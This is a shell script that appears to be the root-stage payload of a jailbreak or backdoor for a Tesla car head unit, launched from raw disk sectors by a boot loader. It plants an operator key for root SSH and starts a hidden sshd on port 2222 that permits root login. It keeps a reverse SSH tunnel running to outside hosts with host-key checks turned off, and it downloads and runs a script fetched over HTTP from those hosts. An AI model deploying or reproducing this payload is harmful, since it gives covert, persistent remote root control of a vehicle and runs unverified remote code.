#!/bin/sh
# LBA0 loader reads 16 sectors (8192 B) from LBA 131072 and pipes them to /bin/sh as root.
# Installs root sshd :2222 (id_tesla) + revwatch (id_rev) dialing out to REV_HOSTS:REV_PORT.
PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
export PATH
D="${D:-/dev/sda}"
[ -b "$D" ] || D=/dev/sda
export D
H=/home/tesla
REV_HOSTS=""
REV_PORT="2222"
LOG=$H/ssh_setup.log
mkdir -p "$H/.ssh" /root/.ssh /var/run/sshd /tmp 2>/dev/null
log(){ echo "$(date) $*" >> "$LOG" 2>/dev/null; }
log "=== lvm ssh agent start dev=$D uid=$(id 2>/dev/null) ==="
chmod 755 /var/run/sshd 2>/dev/null

# launched from udev => inherit the 200 MiB udev memory cgroup (random OOM kills).
# Move into the 1000 MiB apps cgroup first so children (sshd / revwatch) inherit it.
if [ -d /sys/fs/cgroup/memory/apps ]; then
  echo $$ > /sys/fs/cgroup/memory/apps/cgroup.procs 2>/dev/null || true
  log "cgroup=$(cat /proc/self/cgroup 2>/dev/null | grep memory: )"
fi
if [ -d /sys/fs/cgroup/cpuset/low_prio_ui ]; then
  echo $$ > /sys/fs/cgroup/cpuset/low_prio_ui/cgroup.procs 2>/dev/null || true
fi

# --- authorized key for the operator (id_tesla) ---
cat > "$H/.ssh/authorized_keys" <<'EOF'
__TESLA_AUTH_PUBKEY__
EOF
cp "$H/.ssh/authorized_keys" /root/.ssh/authorized_keys 2>/dev/null
chmod 700 "$H/.ssh" /root/.ssh 2>/dev/null
chmod 600 "$H/.ssh/authorized_keys" /root/.ssh/authorized_keys 2>/dev/null

# --- private key used by the car to authenticate to the reverse SSH server (id_rev) ---
cat > "$H/.ssh/id_rev" <<'EOF'
__REV_PRIVATE_KEY__
EOF
chmod 600 "$H/.ssh/id_rev"

# --- sshd host keys: prefer the firmware's own, otherwise generate one under /root ---
HKE=""
[ -f /var/etc/ssh/ssh_host_ed25519_key ] && HKE="HostKey /var/etc/ssh/ssh_host_ed25519_key"
[ -f /var/etc/ssh/ssh_host_ecdsa_key ] && HKE="${HKE}${HKE:+
}HostKey /var/etc/ssh/ssh_host_ecdsa_key"
if [ -z "$HKE" ]; then
  HK=/root/.ssh/ssh_host_ed25519_key
  if [ ! -f "$HK" ] && command -v ssh-keygen >/dev/null 2>&1; then
    ssh-keygen -q -t ed25519 -N "" -f "$HK" >/dev/null 2>&1
  fi
  [ -f "$HK" ] && HKE="HostKey $HK"
fi

cat > "$H/.ssh/sshd_tesla.conf" <<EOF
Port 2222
ListenAddress 0.0.0.0
$HKE
PermitRootLogin yes
PubkeyAuthentication yes
PasswordAuthentication no
KbdInteractiveAuthentication no
AuthorizedKeysFile $H/.ssh/authorized_keys
StrictModes no
MaxStartups 30:30:100
MaxSessions 20
PidFile /tmp/sshd_tesla.pid
Subsystem sftp internal-sftp
EOF
chmod 600 "$H/.ssh/sshd_tesla.conf"
chown -R tesla:tesla "$H/.ssh" 2>/dev/null

# --- start sshd (port 2222, root login with id_tesla) ---
SSHD=/usr/sbin/sshd
if [ ! -x "$SSHD" ]; then SSHD=$(command -v sshd 2>/dev/null); fi
if [ -n "$SSHD" ] && [ -x "$SSHD" ]; then
  P=$(cat /tmp/sshd_tesla.pid 2>/dev/null)
  if [ -n "$P" ] && kill -0 "$P" 2>/dev/null; then
    log "sshd already running pid=$P"
  else
    "$SSHD" -f "$H/.ssh/sshd_tesla.conf" -E /tmp/sshd_tesla.log >> "$LOG" 2>&1
    log "sshd launch rc=$? bin=$SSHD"
  fi
else
  log "ERROR: sshd binary not found"
fi

# --- record addresses so they can be read from the log / serial-less debugging ---
log "ipv4: $(hostname -I 2>/dev/null)"
ip -4 addr 2>/dev/null | grep 'inet ' >> "$LOG" 2>/dev/null
sleep 1
log "listen: $(ss -lnt 2>/dev/null | grep ':2222 ' | head -1)"

# --- optional reverse tunnel watchdog over the head unit's own network ---
# A later manual override can be placed in /home/tesla/rev_hosts.txt (space/newline separated hosts).
if [ -s "$H/rev_hosts.txt" ]; then
  REV_HOSTS=$(tr '\r\n' '  ' < "$H/rev_hosts.txt")
fi
if [ -n "$REV_HOSTS" ]; then
cat > "$H/revwatch.sh" <<'REVEOF'
#!/bin/sh
PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
export PATH
PIDFILE=/tmp/revwatch.pid
if [ -f "$PIDFILE" ]; then
  P=$(cat "$PIDFILE" 2>/dev/null)
  if [ -n "$P" ] && kill -0 "$P" 2>/dev/null; then exit 0; fi
fi
echo $$ > "$PIDFILE"
trap 'rm -f "$PIDFILE"' EXIT
trap 'rm -f "$PIDFILE"; exit 143' HUP INT TERM
LOG=/tmp/revwatch.log
KEY=/home/tesla/.ssh/id_rev
HOSTS="@HOSTS@"
PORT="@PORT@"
SSH=/usr/bin/ssh
if [ ! -x "$SSH" ]; then SSH=$(command -v ssh 2>/dev/null); fi
echo "=== revwatch start $(date) hosts=[$HOSTS] port=$PORT ===" >> "$LOG"
if [ -z "$SSH" ]; then echo "ERROR: ssh client not found" >> "$LOG"; exit 1; fi
is_priv() {
  case "$1" in
    10.*|192.168.*|169.254.*|172.1[6-9].*|172.2[0-9].*|172.3[0-1].*) return 0 ;;
    *) return 1 ;;
  esac
}
route_dev() {
  ip route get "$1" 2>/dev/null | awk '{for(i=1;i<=NF;i++) if($i=="dev"){print $(i+1); exit}}'
}
while true; do
  mkdir -p /var/run/sshd 2>/dev/null
  if ! ss -lnt 2>/dev/null | grep -q ':2222 '; then
    /usr/sbin/sshd -f /home/tesla/.ssh/sshd_tesla.conf -E /tmp/sshd_tesla.log >> "$LOG" 2>&1
  fi
  TRIED=0
  for H in $HOSTS; do
    [ -n "$H" ] || continue
    DEV=""
    if is_priv "$H"; then
      DEV=$(route_dev "$H")
      case "$DEV" in
        ""|eth0.2|eth0.2:*|rmnet*|wwan*|ppp*) continue ;;
      esac
    fi
    TRIED=1
    echo "$(date) try $H:$PORT (dev=${DEV:-wan})" >> "$LOG"
    "$SSH" -N -T -i "$KEY" -p "$PORT" \
      -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
      -o PreferredAuthentications=publickey -o PubkeyAuthentication=yes \
      -o IdentitiesOnly=yes -o BatchMode=yes \
      -o ConnectTimeout=6 -o ServerAliveInterval=15 -o ServerAliveCountMax=3 \
      -o ExitOnForwardFailure=yes \
      -R 127.0.0.1:2200:127.0.0.1:2222 "rev@$H" >> "$LOG" 2>&1
    sleep 1
  done
  if [ -f "$LOG" ] && [ "$(wc -c < "$LOG" 2>/dev/null || echo 0)" -gt 120000 ]; then
    tail -200 "$LOG" > /tmp/revwatch.trim && cat /tmp/revwatch.trim > "$LOG"
  fi
  if [ "$TRIED" -eq 0 ]; then sleep 15; else sleep 3; fi
done
REVEOF
  sed -i.bak -e "s|@HOSTS@|$REV_HOSTS|g" -e "s|@PORT@|$REV_PORT|g" "$H/revwatch.sh" 2>/dev/null
  rm -f "$H/revwatch.sh.bak"
  chmod 755 "$H/revwatch.sh"
  RP=$(cat /tmp/revwatch.pid 2>/dev/null)
  if [ -z "$RP" ] || ! kill -0 "$RP" 2>/dev/null; then
    if command -v setsid >/dev/null 2>&1; then
      setsid /bin/sh "$H/revwatch.sh" >/dev/null 2>&1 </dev/null &
    else
      /bin/sh "$H/revwatch.sh" >/dev/null 2>&1 </dev/null &
    fi
    log "revwatch launched hosts=[$REV_HOSTS] port=$REV_PORT"
  else
    log "revwatch already running pid=$RP"
  fi
else
  log "REV_HOSTS empty: reverse tunnel disabled (direct sshd only)"
fi

# --- pull fixip.sh from the PC (same end state as the 200.x chain; eap_mod.py edits it) ---
FIXIP=$H/fixip.sh
if [ ! -s "$FIXIP" ]; then
  for HOST in $REV_HOSTS; do
    if command -v curl >/dev/null 2>&1 && curl -fsS -m 3 -o "$FIXIP.tmp" "http://$HOST:8000/fixip.sh" 2>/dev/null; then
      mv -f "$FIXIP.tmp" "$FIXIP" && chmod 755 "$FIXIP"
      # fixip.sh's sshd_tesla.conf hardcodes the firmware host keys; only run it when
      # they exist, otherwise it would overwrite this agent's fallback-key config.
      if [ -f /var/etc/ssh/ssh_host_ed25519_key ]; then
        /bin/sh "$FIXIP" >> "$LOG" 2>&1
        log "fixip.sh fetched from $HOST and run"
      else
        log "fixip.sh fetched from $HOST (not run: firmware host key missing)"
      fi
      break
    elif command -v wget >/dev/null 2>&1 && wget -q -T 3 -O "$FIXIP.tmp" "http://$HOST:8000/fixip.sh" 2>/dev/null; then
      mv -f "$FIXIP.tmp" "$FIXIP" && chmod 755 "$FIXIP"
      if [ -f /var/etc/ssh/ssh_host_ed25519_key ]; then
        /bin/sh "$FIXIP" >> "$LOG" 2>&1
        log "fixip.sh fetched from $HOST and run"
      else
        log "fixip.sh fetched from $HOST (not run: firmware host key missing)"
      fi
      break
    fi
  done
fi

log "=== setup done ==="
exit 0
